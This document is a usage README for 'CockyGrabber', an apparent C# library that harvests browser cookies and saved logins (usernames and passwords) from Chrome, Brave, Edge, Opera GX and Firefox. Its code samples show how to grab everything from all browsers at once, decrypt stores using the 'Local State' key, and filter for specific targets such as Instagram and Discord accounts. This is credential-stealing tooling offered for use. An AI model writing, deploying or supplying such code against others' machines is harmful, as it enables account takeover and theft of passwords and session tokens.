## Importing CockyGrabber

```cs
using CockyGrabber;
using CockyGrabber.Grabbers;
```

## Grabbing Cookies

Grabbing stuff with CockyGrabber is really easy!</br>
To set an example here is how to collect Chrome cookies:

```cs
ChromeGrabber grabber = new ChromeGrabber(); // Create Grabber
var cookies = grabber.GetCookies(); // Collect all Cookies with GetCookies()

// Print the Hostname, Name, and Value of every cookie:
foreach(Chromium.Cookie cookie in cookies) // Since Chrome is a Chromium-based Browser it uses Chromium Cookies
{
    string cookieHostname = cookie.HostKey;
    string cookieName = cookie.Name;
    string cookieValue = cookie.EncryptedValue;
    Console.WriteLine($"{cookieHostname}: {cookieName} = {cookieValue}");
}
```

*To collect the Cookies of any other Chromium-based Browser just replace `ChromeGrabber` with `OperaGxGrabber`, `BraveGrabber`, or `EdgeGrabber`, and so on...*

</br>

Browsers like Firefox, which are based on other engines have their own classes, such as 'Firefox.Cookie' since they aren't Chromium-based:

```cs
FirefoxGrabber grabber = new FirefoxGrabber(); // Create Grabber
var cookies = grabber.GetCookies(); // Collect all Cookies with GetCookies()

// Print Hostname, Name, and Value of every cookie:
foreach(Firefox.Cookie cookie in cookies) // Firefox has its own engine and therefore its own Cookie class (Firefox.Cookie)
{
    string cookieHostname = cookie.Host;
    string cookieName = cookie.Name;
    string cookieValue = cookie.Value;
    Console.WriteLine($"{cookieHostname}: {cookieName} = {cookieValue}");
}
```

## Grabbing Logins

CockyGrabber can also grab Login Data such as Usernames and Passwords.

Here is an example with the `BraveGrabber()`:

```cs
BraveGrabber grabber = new BraveGrabber(); // Create Grabber
var logins = grabber.GetLogins(); // Collect all Logins with GetLogins()

// Print the Origin(URL), Username value and Password value of every Login:
foreach(Chromium.Login login in logins) // Since Brave is a Chromium-based Browser it uses Chromium Logins
{
    string loginUrl = login.OriginUrl;
    string loginUsername = login.UsernameValue;
    string loginPassword = login.PasswordValue;
    Console.WriteLine($"{loginUrl}: {loginUsername} = {loginPassword}");
}
```

*Same thing goes here if you want to collect OperaGx, Chrome or Edge Cookies just replace `BraveGrabber` with `OperaGxGrabber`, `EdgeGrabber`, ...*

</br>

... And if you want to grab Logins from non-Chromium based browsers like firefox then you'll need to use a special class such as `Firefox.Login` like depicted in the [Cookie Grabber](#grabbing-cookies) example:

```cs
FirefoxGrabber grabber = new FirefoxGrabber();
var logins = grabber.GetLogins();

foreach(Firefox.Login login in logins)
// ...
```

## Grabbing data from multiple Browsers

CockyGrabber provides a `UniversalGrabber` which can be used to grab Cookies, Logins, and such from multiple Browsers.</br>
Here is an example showing how to grab stuff from all Chromium browsers:

```cs
UniversalGrabber grabber = new UniversalGrabber(); // Create Grabber

var cookies = grabber.GetAllChromiumCookies(); // Collect the Cookies from all Chromium based browsers
var logins = grabber.GetAllChromiumLogins(); // Collect the Logins from all Chromium based browsers
```

and here is how to get **EVERYTHING**:

```cs
UniversalGrabber grabber = new UniversalGrabber(); // Create Grabber

var all_cookies = grabber.GetAllCookies(); // Collect Cookies from ALL browsers
var chromium_cookies = all_cookies.Item1; // Simplify the grabbed Chromium Cookies
var firefox_cookies = all_cookies.Item2; // Simplify the grabbed Firefox Cookies

var all_logins = grabber.GetAllLogins(); // Collect Logins from ALL browsers
var chromium_logins = all_logins.Item1; // Simplify the grabbed Chromium Logins
var firefox_logins = all_logins.Item2; // Simplify the grabbed Firefox Logins
```

## Getting specific data by Headers

Say you want to grab the cookies or logins of a specific hostname/website; how would you do it?
You use the *"Get-By Methods"* like `GetCookiesBy()` or `GetLoginsBy()`! Here is an example with the `EdgeGrabber`:

```cs
EdgeGrabber grabber = new EdgeGrabber(); // Create the EdgeGrabber
```

```cs
// Collect all Instagram Cookies:
var instagram_cookies = grabber.GetCookiesBy(Chromium.CookieHeader.host_key, ".instagram.com");

// Collect all Discord Logins:
var discord_logins = grabber.GetLoginsBy(Chromium.LoginHeader.origin_url, "https://discord.com/login");

// Collect the Logins that have the same password as you specified:
var logins_by_pswd = grabber.GetLoginsBy(Chromium.LoginHeader.password_value, "password123");
```

and here you have an example with the `FirefoxGrabber`:

```cs
FirefoxGrabber grabber = new FirefoxGrabber(); // Create the FirefoxGrabber

// Collect all Roblox Cookies:
var firefox_roblox_cookies = grabber.GetCookiesBy(Firefox.CookieHeader.host, ".roblox.com");
```

> *(A documentation for the Item Headers such as `Chromium.LoginHeader` and `Firefox.LoginHeader` will come in near future)*

## Catching Exceptions

CockyGrabber also gives you the option to catch unexpected occurrences like errors:

```cs
try
{
    // Grab them Cookies and Logins:
    var c = grabber.GetCookies();
    var l = grabber.GetLogins();
}
catch (CookieDatabaseNotFoundException e) // COOKIE DATABASE NOT FOUND
{
    Console.WriteLine("ERROR! The Cookie DB couldn't be found!");
    Console.WriteLine("Original Exception: " + e);
}
catch (LoginDatabaseNotFoundException e) // LOGIN DATABASE NOT FOUND
{
    Console.WriteLine("ERROR! The Login DB couldn't be found!");
    Console.WriteLine("Original Exception: " + e);
}
catch (LocalStateNotFoundException e) // 'LOCAL STATE' FILE THAT STORES THE KEY FOR THE DECRYPTION WAS NOT FOUND
{
    Console.WriteLine("ERROR! The 'Local State' file couldn't be found!");
    Console.WriteLine("Original Exception: " + e);
}
```
